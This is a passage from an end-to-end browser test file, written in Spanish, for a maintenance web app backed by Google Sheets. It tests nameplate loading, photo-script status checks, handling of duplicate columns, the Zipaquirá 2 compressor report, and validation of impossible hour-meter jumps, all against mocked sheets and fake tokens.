      /2 equipo/.test(r.msg) && /1 no se cargaron/.test(r.msg) && /repetidos.*Secador Kaeser 2/.test(r.msg) && /Equipo Inventado/.test(r.pregunta) && /los demás equipos quedan como estaban/.test(r.pregunta)
      && r.kaeser2 === 'MOD-K2 | SER-K2 | Kit A\nKit B | true' && r.reemplazado === 'MOD-VIEJO' && /3 equipo/.test(r.resumen)
      && hoja[0][0] === 'Equipo' && k2[col('NumeroSerie')] === 'SER-K2' && k2[col('KitsMantenimiento')] === 'Kit A\nKit B'
      && hoja.some(f => f[0] === 'Secador #1 - Hankinson') && !hoja.some(f => f[0] === 'Equipo Inventado'), { r, hoja });
    check('Recepción: las bombas de vacío llevan los datos de placa de la bomba y de su motor, en dos secciones, llenos con los datos cargados; los compresores siguen con los suyos',
      /1 equipo/.test(r.bombaMsg) && /Recepción \| Datos de placa de la bomba \| Datos de placa del motor/.test(r.bomba.secciones)
      && r.bomba.valores === 'Marca Prueba,SER-B5,10X5,9.5 psia,Motores Prueba,40,440,RODA-1' && r.bomba.aviso && r.bomba.sinCapacidadCfm && r.compresor
      && b5[col('MotorRodamientoDE')] === 'RODA-1' && b5[col('TamanoBomba')] === '10X5', { bomba: r.bomba, msg: r.bombaMsg, compresor: r.compresor, b5 });
    check('Auditoría S-10: el formato trae una fila por equipo de la sede con lo cargado; sin la columna Equipo no carga y un operario no puede',
      /^\uFEFF?Equipo;/.test(r.formato.titulos) && r.formato.filas >= r.formato.equipos && /;MOD-K2;/.test(r.formato.kaeser2) && /"Kit A\nKit B"/.test(r.formato.kaeser2)
      && /No se encontraron datos/.test(r.sinTitulos) && /Solo un administrador/.test(r.avisos) && fake.hoja(ids.ord, 'DatosPlacaEquipos').length === 5,
      { formato: r.formato, sinTitulos: r.sinTitulos, avisos: r.avisos });
    check('Auditoría S-10: sin errores de JS', !errs.length, errs.slice(0, 2));
    await ctx.close();
  }
  {
    // Herramientas → "Scripts de fotos": dice en qué está el script de fotos
    // de cada sede (actualizado, versión vieja, frase distinta a la del
    // proxy, le falta una propiedad, no responde) con solo consultas de
    // lectura de un archivo que no existe.
    const pedidos = [];
    const comportamiento = {}; // id del script → cómo responde
    const json = (r, cuerpo) => r.fulfill({ status: 200, contentType: 'application/json', headers: { 'Access-Control-Allow-Origin': '*' }, body: JSON.stringify(cuerpo) });
    const { ctx, p, errs } = await nuevaPagina(b, { '**/macros/s/**': r => {
      const u = new URL(r.request().url());
      const id = u.pathname.split('/')[3];
      pedidos.push(r.request().method() + ' ' + (u.searchParams.get('id') || '') + (u.searchParams.get('pase') ? ' con pase' : ''));
      const modo = comportamiento[id];
      if (modo === 'cae') return r.abort();
      if (modo === 'viejo') return json(r, { ok: false, mensaje: 'Archivo no encontrado' });
      if (modo === 'otraClave') return json(r, { ok: false, paseInvalido: true, mensaje: 'Pase de fotos inválido o vencido.' });
      if (modo === 'sinPropiedad') return json(r, { ok: false, mensaje: 'Falta la propiedad "FOTOS_SECRETO" en Configuración del proyecto → Propiedades del script.' });
      return u.searchParams.get('pase') === 'PASE.prueba.firma'
        ? json(r, { ok: false, mensaje: 'No se encontró el archivo.' })
        : json(r, { ok: false, paseInvalido: true, mensaje: 'Pase de fotos inválido o vencido.' });
    } });
    const urls = await p.evaluate(() => FOTOS_CONFIG);
    const idDe = sede => new URL(urls[sede]).pathname.split('/')[3];
    Object.assign(comportamiento, { [idDe('zipaquira2')]: 'viejo', [idDe('soacha')]: 'otraClave', [idDe('antioquia')]: 'sinPropiedad', [idDe('mexico')]: 'cae' });
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const avisos = []; window.alert = m => avisos.push(String(m));
      googleAccessToken = 'SESS.x'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      usuarioRol = 'operario';
      await revisarScriptsFotos();
      const out = { operario: avisos.join(' | '), abiertaOperario: !!document.getElementById('fotosScriptsOverlay') };
      usuarioRol = 'admin'; operacionAutenticada = true;
      sidebarGrupoExpandido.herramientas = true; renderSidebarOperaciones();
      out.enMenu = !!document.querySelector('#sidebarOperaciones [data-onclick="revisarScriptsFotos()"]');
      document.querySelector('#sidebarOperaciones [data-onclick="revisarScriptsFotos()"]').click();
      for (let i = 0; i < 50 && !document.querySelector('#fotosScriptsLista [data-estado]'); i++) await espera(100);
      out.estados = Object.fromEntries([...document.querySelectorAll('#fotosScriptsLista [data-estado]')].map(d => [d.dataset.sede, d.dataset.estado]));
      out.textoAntioquia = document.querySelector('#fotosScriptsLista [data-sede="antioquia"]')?.textContent.replace(/\s+/g, ' ').trim();
      out.textoSoacha = document.querySelector('#fotosScriptsLista [data-sede="soacha"]')?.textContent.replace(/\s+/g, ' ').trim();
      document.getElementById('fotosScriptsOverlay').querySelector('[aria-label="Cerrar"]').click();
      out.cerrada = !document.getElementById('fotosScriptsOverlay');
      return out;
    });
    check('Scripts de fotos: dice en qué está el de cada sede (actualizado, viejo, frase distinta, falta propiedad, no responde)',
      JSON.stringify(r.estados) === JSON.stringify({ zipaquira: 'listo', zipaquira2: 'viejo', soacha: 'clave', antioquia: 'propiedad', mexico: 'noResponde', peru: 'listo' })
      && /Falta la propiedad "FOTOS_SECRETO"/.test(r.textoAntioquia) && /misma frase que tiene el proxy/.test(r.textoSoacha) && r.enMenu && r.cerrada, r);
    check('Scripts de fotos: solo consulta (GET de un archivo que no existe, sin subir ni borrar) y un operario no la abre',
      pedidos.length > 0 && pedidos.every(x => /^GET revision-de-la-app( con pase)?$/.test(x)) && /Solo un administrador/.test(r.operario) && !r.abiertaOperario,
      { pedidos: [...new Set(pedidos)], operario: r.operario });
    check('Scripts de fotos: sin errores de JS', !errs.length, errs.slice(0, 2));
    await ctx.close();
  }
  {
    // Variables sin lecturas: en vez de solo "no hay reportes", dice qué hay
    // en la hoja (fechas de ese equipo, un nombre parecido, fechas en otro
    // formato, la pestaña que no existe). Y una columna repetida vacía más a
    // la derecha ya no borra el equipo leído en la primera.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const { id, cols } = await p.evaluate(() => ({ id: OPERACIONES.zipaquira.spreadsheetId, cols: REPORTE_COMPRESORES_COLS }));
    const fila = (Fecha, Compresor, extra = {}) => cols.map(c => ({ Codigo: 'RC-1', Fecha, Hora: '6:00 a.m.', Tecnico: 'T', Compresor, Estado: 'Activo', ...extra })[c] ?? '7');
    const ver = () => p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; operacionActual = 'zipaquira'; operacionAutenticada = true;
      GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      delete _cacheLecturasHojas[SH.reporteCompresores];
      if (!document.getElementById('varEquipo-compresores')) { abrirVariables('compresores'); await espera(300); }
      document.getElementById('varEquipo-compresores').value = 'Compresor de Alta Presión #1';
      document.getElementById('varDesde-compresores').value = '2026-10-01';
      document.getElementById('varHasta-compresores').value = '2026-11-30';
      const cont = document.getElementById('varGraficas-compresores');
      cont.innerHTML = '';
      document.querySelector('[data-onclick="variablesGraficar(\'compresores\')"]').click();
      for (let i = 0; i < 40 && !cont.textContent.trim(); i++) await espera(100);
      await espera(300);
      return { texto: cont.textContent.replace(/\s+/g, ' ').trim().slice(0, 300), graficas: !!cont.querySelector('canvas') || /lecturas ·/.test(cont.textContent) };
    });
    const r = {};
    r.sinPestana = await ver();
    fake.crear(id, 'ReporteCompresores', [cols, fila('2026-09-03', 'Compresor de Alta Presión #1'), fila('2026-09-20', 'Compresor de Alta Presión #1'), fila('2026-11-01', 'Compresor de Baja Presión #1')]);
    r.fueraDeRango = await ver();
    fake.crear(id, 'ReporteCompresores', [cols, fila('2026-11-01', 'Compresor de Alta Presion #1'), fila('2026-11-02', 'Compresor de Alta Presion #1')]);
    r.parecido = await ver();
    fake.crear(id, 'ReporteCompresores', [cols, fila('1/11/2026', 'Compresor de Alta Presión #1')]);
    r.otroFormato = await ver();
    // Una columna "Compresor" repetida al final, vacía: no borra la primera.
    fake.crear(id, 'ReporteCompresores', [[...cols, 'Compresor'], [...fila('2026-11-01', 'Compresor de Alta Presión #1'), ''], [...fila('2026-11-02', 'Compresor de Alta Presión #1'), '']]);
    r.repetida = await ver();
    check('Variables sin lecturas: dice qué hay en la hoja (pestaña que no existe, fechas del equipo, nombre parecido, fechas en otro formato)',
      /Todavía no existe la pestaña «ReporteCompresores»/.test(r.sinPestana.texto)
      && /Hay 2 reportes de «Compresor de Alta Presión #1», del 03\/09\/2026 al 20\/09\/2026; ninguno entre el 01\/10\/2026 y el 30\/11\/2026/.test(r.fueraDeRango.texto)
      && /Hay 2 reportes de «Compresor de Alta Presion #1», que se parece pero no es igual/.test(r.parecido.texto)
      && /no vienen como AAAA-MM-DD \(por ejemplo «1\/11\/2026»\)/.test(r.otroFormato.texto), r);
    check('Variables: una columna repetida vacía más a la derecha ya no borra el equipo (se grafica)', r.repetida.graficas && !/reportes/.test(r.repetida.texto.slice(0, 40)), r.repetida);
    check('Variables sin lecturas: sin errores de JS', !errs.length, errs.slice(0, 2));
    await ctx.close();
  }
  {
    // Columna repetida en las demás lecturas de hojas (_filaComoObjeto): una
    // copia vacía más a la derecha, sobrante de una versión vieja de la hoja,
    // no borra el valor de la primera. Antes solo Variables y Novedades lo
    // tenían en cuenta: las órdenes perdían el equipo y sus tareas, y los
    // repuestos comprometidos de Inventario salían vacíos.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const id = await p.evaluate(() => OPERACIONES.zipaquira.spreadsheetId);
    fake.crear(id, 'Ordenes', [['NumeroOrden', 'Title', 'Equipo', 'Estado', 'Equipo', 'NumeroOrden'], ['OT-1', 'Cambio de aceite', 'CA1', 'Pendiente', '', '']]);
    fake.crear(id, 'Tareas', [['NumeroOrden', 'Descripcion', 'NumeroOrden'], ['OT-1', 'Revisar nivel', '']]);
    fake.crear(id, 'Repuestos', [['NumeroOrden', 'Codigo', 'Nombre', 'Cantidad', 'Cantidad', 'NumeroOrden'], ['OT-1', 'F-1', 'Filtro de aceite', '2', '', '']]);
    const r = await p.evaluate(async () => {
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; operacionActual = 'zipaquira'; operacionAutenticada = true;
      GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      const o = (await cargarOrdenesDeSheets()).find(x => x.NumeroOrden === 'OT-1') || {};
      const vistas = [];
      await eliminarFilasDondeCumple(SH.tareas, f => { vistas.push(f.NumeroOrden); return false; });
      return {
        orden: { equipo: o.Equipo, tareas: (o.tareas || []).map(t => t.descripcion) },
        comprometidos: (await _leerRepuestosComprometidos('zipaquira')).map(c => c.codigo + ' x' + c.cantidad),
        vistas,
        proyectos: _proyFilasAObjetos([['Nombre', 'Monto', 'Nombre', ''], ['Bodega', 5, '', 'nota'], ['', '', '', '']], []),
        sueltos: _filaComoObjeto(['A', 'B', 'A', '', 'B'], ['1', '', '', 'x', '2']),
      };
    });
    check('Columna repetida vacía: no borra el equipo ni las tareas de una orden, ni los repuestos comprometidos',
      r.orden.equipo === 'CA1' && r.orden.tareas.join() === 'Revisar nivel' && r.comprometidos.join() === 'F-1 x2', r);
    check('Columna repetida vacía: el borrado de filas y Proyectos leen el primer valor (y las columnas sin nombre no se leen)',
      r.vistas.join() === 'OT-1' && r.proyectos.length === 1 && r.proyectos[0].Nombre === 'Bodega' && r.proyectos[0].Monto === 5 && !('' in r.proyectos[0])
      && JSON.stringify(r.sueltos) === '{"A":"1","B":"2"}', r);
    check('Columna repetida vacía: sin errores de JS', !errs.length, errs.slice(0, 2));
    await ctx.close();
  }
  {
    // Reporte de compresores de Zipaquirá 2: su pestaña, junto a la de Máquinas de Formación,
    // sus 18 compresores sin los IR, todos con su formato (las 14 variables de
    // la sala y el horómetro), sin franja horaria; las horas pasan al Plan, un
    // reporte guardado con el formato anterior se sigue viendo con sus valores,
    // y Zipaquirá 1 sigue igual.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const id = await p.evaluate(() => OPERACIONES.zipaquira2.spreadsheetId);
    // La hoja ya existe con las columnas del formato anterior y un reporte de entonces.
    fake.crear(id, 'ReporteCompresores', [['Codigo', 'Fecha', 'Hora', 'Tecnico', 'TecnicoOtro', 'Compresor', 'EstadoHoraFecha', 'BPresionSistema', 'BHorasUso', 'RegistradoPor', 'FechaRegistro', 'Estado'],
      ['RC-0001', '2026-11-20', '', 'Yesid Ulloa', '', 'JOY 5', '', '88', '', 'Ana', '2026-11-20T13:00:00.000Z', 'Activo']]);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const avisos = []; window.alert = m => avisos.push(String(m));
      const preguntas = []; window.confirmarAccion = async o => { preguntas.push(o.titulo); return false; };
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira2'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira2.spreadsheetId;
      const visibles = sel => [...document.querySelectorAll(sel)].filter(x => getComputedStyle(x).display !== 'none').map(x => x.textContent.trim());
      await showPanel('cronograma'); await espera(600);
      // Reportes arranca en la entrega de turno de la sala; de ahí, a Compresores.
      const abreEn = document.querySelector('#panel-cronograma .inv-subtab.active')?.dataset.crontab;
      cronMostrarSubTab('compresores'); await espera(600);
      const out = {
        tecnicas: [...document.querySelectorAll('#cronGrupoTecnicos .inv-subtab')].filter(b => getComputedStyle(b).display !== 'none').map(_portadaNombreTab).join(' | '),
        abreEn,
        horaOculta: getComputedStyle(document.getElementById('rc_hora').closest('.field')).display === 'none',
        horaFechaOculta: getComputedStyle(document.getElementById('rc_estadoHoraFecha').closest('.field')).display === 'none',
        fechaEditable: !document.getElementById('rc_fecha').readOnly,
        grupos: [...document.querySelectorAll('#rc_compresor optgroup')].map(g => g.label + ':' + g.children.length).join(' | '),
        conIR: [...document.querySelectorAll('#rc_compresor option')].some(o => /^IR\b/.test(o.value)),
      };
      const llenar = (compresor, valor, horas) => {
        document.getElementById('rc_compresor').value = compresor; _actualizarCamposMedicionesCompresor();
        const campos = _camposReporteCompresor(compresor);
        campos.forEach(c => { document.getElementById('rc_' + c.id).value = c.horometro ? horas : valor; });
        return campos.length;
      };
      // Baja: JOY 2, con un técnico nuevo escrito en "Otras"
      document.getElementById('rc_tecnico').value = 'Otras';
      document.getElementById('rc_tecnicoOtro').value = 'Técnico Uno';
      out.camposBaja = llenar('JOY 2', '12.5', '45300');
      out.formato = [...document.querySelectorAll('#rc_camposMediciones label')].map(l => l.textContent.replace(/\s*\*$/, '').trim()).join(' | ');
      await guardarReporteCompresor();
      out.msgBaja = document.getElementById('rc_msg').textContent;
      // Alta: CA1, con un operario de la lista. Quien entró por "Otras" no
      // se suma: la lista de Zipaquirá 2 es solo la de sus operarios.
      out.tecnicos = [...document.getElementById('rc_tecnico').options].map(o => o.textContent).join('|');
      document.getElementById('rc_tecnico').value = 'Carlos Peña';
      out.camposAlta = llenar('CA1', '20', '30100');
      await guardarReporteCompresor();
      out.msgAlta = document.getElementById('rc_msg').textContent;
      document.getElementById('rc_filtroDesde').value = _isoLocal(new Date()); renderTablaReportesCompresores();
      out.tabla = [...document.querySelectorAll('#rc_tablaWrap tbody tr')].map(tr => [...tr.cells].slice(2, 5).map(c => c.textContent.trim()).join('/')).join(' | ');
      // Un horómetro que baja pregunta antes de guardar (y aquí se cancela)
      document.getElementById('rc_tecnico').value = 'Carlos Peña';
      llenar('JOY 2', '12.5', '45000');
      await guardarReporteCompresor();
      out.preguntaHorometro = preguntas.join(' | ');
      // Una fecha futura no se acepta
      const manana = new Date(); manana.setDate(manana.getDate() + 1);
      document.getElementById('rc_fecha').value = _isoLocal(manana); document.getElementById('rc_fecha').dispatchEvent(new Event('change'));
      llenar('JOY 3', '1', '100');
      await guardarReporteCompresor();
      out.futura = document.getElementById('rc_msg').textContent;
      // En Zipaquirá 2 se guarda aunque falten mediciones; lo que se escribe tiene que ser un número
      document.getElementById('rc_fecha').value = _isoLocal(new Date()); document.getElementById('rc_fecha').dispatchEvent(new Event('change'));
      document.getElementById('rc_tecnico').value = 'Carlos Peña';
      document.getElementById('rc_compresor').value = 'JOY 4'; _actualizarCamposMedicionesCompresor();
      document.getElementById('rc_z2PresionSistema').value = 'abc';
      await guardarReporteCompresor();
      out.parcialMalo = document.getElementById('rc_msg').textContent;
      document.getElementById('rc_z2PresionSistema').value = '95';
      const preguntasAntes = preguntas.length;
      await guardarReporteCompresor();
      out.parcial = document.getElementById('rc_msg').textContent;
      out.parcialSinPregunta = preguntas.length === preguntasAntes;
      out.verReporte = _construirHtmlReporteCompresor(allReportesCompresores.find(x => x.Compresor === 'CA1'));
      // El de antes del formato nuevo se ve con sus valores (y no con casillas vacías del nuevo)
      const viejo = _construirHtmlReporteCompresor(allReportesCompresores.find(x => x.Codigo === 'RC-0001'));
      out.viejo = { presion: />88</.test(viejo) && /Presión del sistema/.test(viejo), sinNuevo: !/Presión de carga/.test(viejo) };
      // Zipaquirá 1 sigue con sus 7 reportes técnicos (más Bombas de Vacío), la franja horaria y sus 7 compresores
      operacionActual = 'zipaquira'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      Object.keys(_cacheEncabezadosHoja).forEach(k => delete _cacheEncabezadosHoja[k]); _hojasExistentesCache = null;
      await inicializarPanelCronograma(); cronMostrarSubTab('compresores'); await espera(300);
      out.zipa1 = {
        tecnicas: visibles('#cronGrupoTecnicos .inv-subtab').length,
        hora: getComputedStyle(document.getElementById('rc_hora').closest('.field')).display !== 'none',
        fechaFija: document.getElementById('rc_fecha').readOnly,
        compresores: document.querySelectorAll('#rc_compresor option[value]:not([value=""])').length,
        tecnicos: document.querySelectorAll('#rc_tecnico option').length,
        horaFecha: getComputedStyle(document.getElementById('rc_estadoHoraFecha').closest('.field')).display !== 'none',
      };
      document.getElementById('rc_compresor').value = 'Compresor de Baja Presión #1'; _actualizarCamposMedicionesCompresor();
      out.zipa1.pdt = !!document.getElementById('rc_pdtFiltroAire') && ['A', 'B', 'C'].every(l => !!document.getElementById('rc_tempEstator' + l));
      out.avisos = avisos;
      return out;
    });
    const rep = fake.hoja(id, 'ReporteCompresores');
    const horas = fake.hoja(id, 'HorasEquipos');
    const col = (filas, n) => filas[0] ? filas[0].indexOf(n) : -1;
    const filaJoy = rep.find(f => f[col(rep, 'Compresor')] === 'JOY 2') || [];
    const filaCa = rep.find(f => f[col(rep, 'Compresor')] === 'CA1') || [];
    const nuevas = ['Z2PresionSistema', 'Z2PresionCarga', 'Z2Amperaje', 'Z2ValvulaEntrada', 'Z2ValvulaSalida', 'Z2TempAceite', 'Z2PresionAceite',
      'Z2VibracionEtapa1', 'Z2VibracionEtapa2', 'Z2VibracionEtapa3', 'Z2TempEntradaAgua', 'Z2TempSalidaAgua', 'Z2TempCojineteAcople', 'Z2TempCojineteLibre', 'Z2HorasUso'];
    const horasDe = e => (horas.find(f => f[col(horas, 'Equipo')] === e) || [])[col(horas, 'HorasActuales')];
    check('Reporte de compresores Zipaquirá 2: sus pestañas son Compresores, Máquinas de Formación, Secadores y Bombas de Vacío (Reportes arranca en la entrega de turno), sin franja horaria y con sus 22 compresores, los IR incluidos',
      r.tecnicas === 'Compresores | Máquinas de Formación | Secadores | Bombas de Vacío' && r.abreEn === 'entregasala' && r.horaOculta && r.horaFechaOculta && r.fechaEditable
      && r.grupos === 'Baja Presión:10 | Alta Presión:12' && r.conIR, r);
    check('Reporte de compresores Zipaquirá 2: Baja y Alta con el mismo formato (las 14 variables de la sala, en su orden, y el horómetro), sin la pregunta de hora/fecha del compresor',
      r.camposBaja === 15 && r.camposAlta === 15
      && r.formato === 'Presión del sistema [PSI] | Presión de carga [PSI] | Amperaje [Amps] | Posicionamiento válvula de entrada [%] | Posicionamiento válvula de salida [%] | Temperatura de aceite [°C] | Presión de aceite [PSI] | Vibración 1.ª etapa [Mil] | Vibración 2.ª etapa [Mil] | Vibración 3.ª etapa [Mil] | Temperatura de entrada de agua [°C] | Temperatura de salida de agua [°C] | Temperatura cojinete lado acople [°C] | Temperatura cojinete lado libre [°C] | Horas de uso del equipo',
      { campos: [r.camposBaja, r.camposAlta], formato: r.formato });
    check('Reporte de compresores Zipaquirá 2: se guarda en las columnas nuevas (la hoja conserva las del formato anterior), sin hora, y las horas pasan al Plan; un reporte de antes se ve con sus valores',
      nuevas.every(c => col(rep, c) > 0) && col(rep, 'BPresionSistema') > 0 && filaJoy[col(rep, 'EstadoHoraFecha')] === ''
      && /Horas de JOY 2 actualizadas/.test(r.msgBaja) && /Horas de CA1 actualizadas/.test(r.msgAlta)
      && rep.length === 5 && filaJoy[col(rep, 'Hora')] === '' && filaJoy[col(rep, 'Z2HorasUso')] === '45300' && filaJoy[col(rep, 'Z2VibracionEtapa3')] === '12.5'
      && filaJoy[col(rep, 'TecnicoOtro')] === 'Técnico Uno' && filaJoy[col(rep, 'BPresionSistema')] === ''
      && filaCa[col(rep, 'Z2HorasUso')] === '30100' && filaCa[col(rep, 'Z2PresionCarga')] === '20' && filaCa[col(rep, 'Tecnico')] === 'Carlos Peña'
      && horasDe('JOY 2') === '45300' && horasDe('CA1') === '30100' && r.viejo.presion && r.viejo.sinNuevo,
      { msgBaja: r.msgBaja, msgAlta: r.msgAlta, cols: rep[0], filaJoy, filaCa, horas, viejo: r.viejo });
    check('Reporte de compresores Zipaquirá 2: el técnico se elige de sus 5 operarios (o "Otras"), aunque haya reportes con otros nombres',
      r.tecnicos === 'Seleccionar...|Arlins Vela|Carlos Peña|Cristian Rozo|Jefry Gomez|Yesid Ulloa|Otras', r.tecnicos);
    check('Reporte de compresores Zipaquirá 2: la tabla y el reporte muestran la hora en que se guardó y la sede; horómetro que baja pregunta; sin fechas futuras',
      /^\d{1,2}:\d{2}/.test(r.tabla.split('/')[0]) && !/undefined|NaN/.test(r.tabla) && /CO O-I ZIPAQUIRA 2/.test(r.verReporte)
      && /El horómetro de JOY 2 no debería bajar/.test(r.preguntaHorometro) && /no puede ser posterior a hoy/.test(r.futura),
      { tabla: r.tabla, pregunta: r.preguntaHorometro, futura: r.futura });
    const filaJoy4 = rep.find(f => f[col(rep, 'Compresor')] === 'JOY 4') || [];
    check('Reporte de compresores Zipaquirá 2: se guarda aunque falten mediciones (y lo dice); lo que se escribe tiene que ser un número; sin horómetro no pregunta ni toca las horas',
      /debe tener un número/.test(r.parcialMalo) && /Reporte guardado correctamente\. Quedaron 14 campos vacíos\./.test(r.parcial) && r.parcialSinPregunta
      && filaJoy4[col(rep, 'Z2PresionSistema')] === '95' && filaJoy4[col(rep, 'Z2HorasUso')] === '' && horasDe('JOY 4') === undefined,
      { malo: r.parcialMalo, parcial: r.parcial, filaJoy4: filaJoy4.slice(0, 10) });
    check('Reporte de compresores: Zipaquirá 1 sigue con sus 7 reportes técnicos (más Bombas de Vacío, Vibraciones y Termografía), la franja horaria, sus 7 compresores, su lista de técnicos, la pregunta de hora/fecha, la PDT y las temperaturas de estator',
      r.zipa1.tecnicas === 11 && r.zipa1.hora && r.zipa1.fechaFija && r.zipa1.compresores === 7 && r.zipa1.tecnicos > 10
      && r.zipa1.horaFecha && r.zipa1.pdt, r.zipa1);
    check('Reporte de compresores Zipaquirá 2: sin errores de JS ni avisos', errs.length === 0 && r.avisos.length === 0, { errs: errs.slice(0, 2), avisos: r.avisos });
    await ctx.close();
  }
  {
    // Horómetro imposible: si sube más de lo que el equipo pudo trabajar desde
    // la última lectura (como el 31.832 que entró por 21.832 cuatro horas
    // después), "Guardar de todas formas" ya no basta: hay que volver a
    // escribirlo y solo se guarda si coincide. Un salto grande pero posible
    // (semanas sin reportar) y uno que no se puede medir en el tiempo siguen
    // con la pregunta de siempre.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const id = await p.evaluate(() => OPERACIONES.zipaquira2.spreadsheetId);
    const [hace4h, hace60d] = await p.evaluate(() => [4, 60 * 24].map(h => new Date(Date.now() - h * 3600000).toLocaleString('es-CO')));
    fake.crear(id, 'HorasEquipos', [
      ['Equipo', 'HorasActuales', 'UltimaActualizacion', 'HoraBaseInformes'],
      ['JOY 2', '21832', hace4h, ''],
      ['JOY 3', '21832', hace4h, ''],
      ['JOY 4', '20000', 'sin fecha', ''],
      ['JOY 5', '20000', hace60d, ''],
    ]);
    await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      window._avisos = []; window.alert = m => window._avisos.push(String(m));
      window._preguntas = []; window.confirmarAccion = async o => { window._preguntas.push(o.titulo); return true; };
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira2'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira2.spreadsheetId;
      await showPanel('cronograma'); await espera(600);
      cronMostrarSubTab('compresores'); await espera(600);
      // Llena el reporte y lo empieza a guardar sin esperar: la ventana que
      // pide el horómetro se contesta desde afuera, como un operario.
      window._guardar = (compresor, horas) => {
        document.getElementById('rc_fecha').value = _isoLocal(new Date()); document.getElementById('rc_fecha').dispatchEvent(new Event('change'));
        document.getElementById('rc_tecnico').value = 'Otras';
        document.getElementById('rc_tecnicoOtro').value = 'Técnico Uno';
        document.getElementById('rc_compresor').value = compresor; _actualizarCamposMedicionesCompresor();
        _camposReporteCompresor(compresor).forEach(c => { document.getElementById('rc_' + c.id).value = c.horometro ? horas : '10'; });
        window._preguntasAntes = window._preguntas.length;
        window._guardado = guardarReporteCompresor();
      };
    });
    const ventana = '.confirmar-fondo form';
    const estado = () => p.evaluate(sel => {
      const f = document.querySelector(sel);
      return { abierta: !!f, titulo: f ? f.querySelector('.confirmar-titulo').textContent : '', texto: f ? f.querySelector('.confirmar-texto').textContent : '',
        error: f ? f.querySelector('.confirmar-error').textContent : '', boton: f ? f.querySelector('[data-respuesta="si"]').textContent : '' };
    }, ventana);
    const terminar = () => p.evaluate(async () => {
      await window._guardado;
      return { msg: document.getElementById('rc_msg').textContent, preguntas: window._preguntas.slice(window._preguntasAntes) };
    });
    const r = {};
    // 1) 31.832 cuatro horas después de 21.832: pide volver a escribirlo.
    await p.evaluate(() => window._guardar('JOY 2', '31832'));
    await p.waitForSelector(ventana, { timeout: 5000 }); await p.waitForTimeout(550); // la ventana ignora los toques del primer medio segundo
    r.pide = await estado();
    await p.fill(`${ventana} input`, '21832');
    await p.click(`${ventana} [data-respuesta="si"]`);
    r.noCoincide = await estado();
    await p.click(`${ventana} [data-respuesta="no"]`);
    r.corregir = { ...(await terminar()), abierta: (await estado()).abierta };
    r.horasTrasCorregir = (fake.hoja(id, 'HorasEquipos').find(f => f[0] === 'JOY 2') || [])[1];
    r.filasTrasCorregir = fake.hoja(id, 'ReporteCompresores').filter(f => f.includes('JOY 2')).length;
    // 2) Si de verdad marca eso, se escribe otra vez (con punto de miles) y se guarda.
    await p.evaluate(() => window._guardar('JOY 2', '31832'));
    await p.waitForSelector(ventana, { timeout: 5000 }); await p.waitForTimeout(550); // la ventana ignora los toques del primer medio segundo
    await p.fill(`${ventana} input`, '31.832');
    await p.click(`${ventana} [data-respuesta="si"]`);
    r.confirmado = await terminar();
    r.horasConfirmadas = (fake.hoja(id, 'HorasEquipos').find(f => f[0] === 'JOY 2') || [])[1];
    // 3) Lo normal (4 h más en 4 h) no pregunta nada.
    await p.evaluate(() => window._guardar('JOY 3', '21836'));
    r.normal = { ...(await terminar()), abierta: (await estado()).abierta };
    // 4) Sin fecha legible de la última lectura, el salto grande pregunta como siempre.
    await p.evaluate(() => window._guardar('JOY 4', '21500'));
    r.sinFecha = { ...(await terminar()), abierta: (await estado()).abierta };
    // 5) 1.200 h en 60 días sí son posibles: la pregunta de siempre, no la de escribirlo otra vez.
    await p.evaluate(() => window._guardar('JOY 5', '21200'));
    r.posible = { ...(await terminar()), abierta: (await estado()).abierta };
    // La fecha que escribe la app (toLocaleString 'es-CO') se lee bien.
    r.fechas = await p.evaluate(() => {
      const iso = t => { const d = _fechaUltimaLecturaHoras(t); return d ? `${_isoLocal(d)} ${String(d.getHours()).padStart(2, '0')}:${String(d.getMinutes()).padStart(2, '0')}` : null; };
      const ahora = new Date(); ahora.setMilliseconds(0);
      return {
        ida: _fechaUltimaLecturaHoras(ahora.toLocaleString('es-CO'))?.getTime() === ahora.getTime(),
        am: iso('9/11/2026, 2:05:12 a. m.'), pm: iso('9/11/2026, 2:05:12 p. m.'), medianoche: iso('9/11/2026, 12:05:00 a. m.'),
        mediodia: iso('9/11/2026, 12:05:00 p. m.'), h24: iso('09/11/2026 14:05'), vacia: iso(''), otra: iso('2026-11-09'),
      };
    });
    r.avisos = await p.evaluate(() => window._avisos);
    const horas = fake.hoja(id, 'HorasEquipos');
    const horasDe = e => (horas.find(f => f[0] === e) || [])[1];
    check('Horómetro imposible: 31.832 cuatro horas después de 21.832 pide volver a escribirlo, y lo que no coincide no pasa',
      r.pide.abierta && r.pide.titulo === 'El horómetro de JOY 2 no pudo subir tanto' && /21\.832 h \(hace 4 horas\)/.test(r.pide.texto)
      && /10\.000 h más/.test(r.pide.texto) && /como mucho 28 h/.test(r.pide.texto) && /escríbelo otra vez/.test(r.pide.texto) && r.pide.boton === 'Confirmar y guardar'
